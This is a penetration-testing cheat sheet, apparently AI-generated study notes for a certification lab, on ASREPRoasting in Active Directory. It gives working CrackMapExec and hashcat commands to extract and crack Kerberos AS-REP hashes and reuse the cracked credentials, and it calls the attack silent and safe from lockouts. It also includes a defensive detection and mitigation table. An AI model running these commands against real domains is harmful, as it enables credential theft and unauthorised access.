

---

### 📋 Part 2: The Cheat Sheet


---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "Kerberos"
  - "ASREPRoasting"
date: "2026-09-03"
status: complete
difficulty: intermediate
---

# ASREPRoasting with CrackMapExec & Hashcat

> **🎯 Objective:** Identify and exploit Active Directory accounts with "Kerberos Pre-Authentication" disabled to obtain crackable password hashes without triggering account lockouts.

---

## 📋 Overview

ASREPRoasting targets a specific misconfiguration: accounts with the "Do not require Kerberos preauthentication" flag enabled. This allows an attacker to request an encrypted hash of the user's password from the Domain Controller without knowing the password or triggering a failed login attempt. The hash is then cracked offline.

**Key Concepts:**
- Kerberos Pre-Authentication Bypass
- Unauthenticated vs. Authenticated Enumeration
- Hashcat Module 18200
- LDAP FQDN Requirement

---

## 🔍 Phase 1: Discovery & Enumeration

### Prerequisite: Ensure FQDN Resolution
*LDAP attacks in CME will fail if an IP address is used. Add the target to `/etc/hosts`.*
```bash
echo "10.129.203.121 inlanefreight.htb dc01.inlanefreight.htb" | sudo tee -a /etc/hosts
```

### Method 1: Unauthenticated ASREPRoasting (Requires User List)
```bash
# Request AS-REP hashes for a specific list of users without providing a password
crackmapexec ldap dc01.inlanefreight.htb -u users.txt -p '' --asreproast asreproast.out
```

### Method 2: Authenticated ASREPRoasting (Finds ALL vulnerable accounts)
```bash
# Use valid credentials to query the domain for ALL accounts with Pre-Auth disabled
crackmapexec ldap dc01.inlanefreight.htb -u grace -p 'Inlanefreight01!' --asreproast asreproast.out
```

> [!TIP] Why Authenticated is Better
> Method 2 does not rely on guessing usernames. It queries the LDAP directory directly, guaranteeing you find every misconfigured account in the domain, even obscure service accounts you didn't know existed.

---

## 💥 Phase 2: Exploitation (Offline Cracking)

Once you have the `asreproast.out` file containing `$krb5asrep$23$...` hashes, use Hashcat to crack them. This is a completely offline attack and will **not** trigger any network alerts or account lockouts.

### Hashcat Execution
```bash
# -m 18200: Kerberos 5, etype 23, AS-REP
# -a 0: Dictionary attack mode (default)
hashcat -m 18200 asreproast.out /usr/share/wordlists/rockyou.txt
```

### Viewing Cracked Passwords
```bash
# Show the successfully cracked hashes and their plaintext passwords
hashcat -m 18200 asreproast.out /usr/share/wordlists/rockyou.txt --show
```

---

## 🧠 Phase 3: Post-Exploitation

Once a password is cracked (e.g., `noemi:Password!`), you have a new foothold in the domain. 

### Next Steps with New Credentials
1. **Re-run Enumeration:** Use the new account to check for higher privileges, new SMB shares, or BloodHound ingestion.
   ```bash
   crackmapexec smb dc01.inlanefreight.htb -u noemi -p 'Password!' --shares
   crackmapexec smb dc01.inlanefreight.htb -u noemi -p 'Password!' --groups
   ```
2. **Check for Reuse:** Test this new password against other high-value targets (like Domain Admins or SQL Servers) using password spraying techniques.
3. **WinRM/RDP Access:** Check if this new user has interactive logon rights.
   ```bash
   crackmapexec winrm dc01.inlanefreight.htb -u noemi -p 'Password!'
   ```

---

## 🗺️ Exam Mental Model

```text
Gather Users (NULL/OSINT) -> Check for Pre-Auth Disabled (Unauthenticated OR Authenticated LDAP) -> Extract $krb5asrep$23$ Hash -> Crack Offline with Hashcat (-m 18200) -> Use New Creds for Deeper Enumeration.
```

> [!SUCCESS] ASREPRoasting Rule of Thumb
> ASREPRoasting is a **silent** attack. It does not increment the `badpwdcount` and does not trigger account lockouts, making it one of the safest initial foothold techniques in Active Directory.

---

## 🛡️ Defensive Perspective

| Misconfiguration | Detection | Mitigation |
|---|---|---|
| Pre-Authentication Disabled | Event ID 4768 (Kerberos TGT requested) with "Pre-Auth" failed/not required. | Enforce "Kerberos Pre-Authentication" for all users via GPO. |
| Offline Hash Cracking | N/A (Happens outside the network) | Enforce strong, long passwords (14+ chars) and MFA so cracked hashes are useless. |
| Legacy Service Accounts | Audit of accounts with "Do not require Kerberos preauthentication" checked. | Replace legacy apps requiring this setting; use Managed Service Accounts (gMSA) instead. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. ASREPRoasting targets accounts with "Do not require Kerberos preauthentication" enabled.
> 2. It is a **silent** attack: it does not trigger account lockouts or increment `badpwdcount`.
> 3. LDAP commands in CME **require an FQDN**, not an IP address.
> 4. Authenticated ASREPRoasting (`-u valid_user -p valid_pass`) is superior because it finds *all* vulnerable accounts, not just the ones on your list.
> 5. The Hashcat module for AS-REP hashes is always **`-m 18200`**.

---

## 🔗 Related Topics

- [[Kerberoasting: TGS Ticket Extraction]]
- [[Hashcat: Common Cheatsheet & Modules]]
- [[Active Directory: Kerberos Pre-Authentication]]
- [[CrackMapExec: LDAP Enumeration]]

---

## 🧪 Practice

- [ ] Add a target DC's FQDN to your `/etc/hosts` file.
- [ ] Run an unauthenticated ASREPRoast attack using a known user list.
- [ ] Run an authenticated ASREPRoast attack to find hidden service accounts.
- [ ] Successfully crack an extracted `$krb5asrep$23$` hash using Hashcat `-m 18200`.
```

Let me know if you are ready for the next section, or if you'd like to dive deeper into how Kerberoasting differs from ASREPRoasting!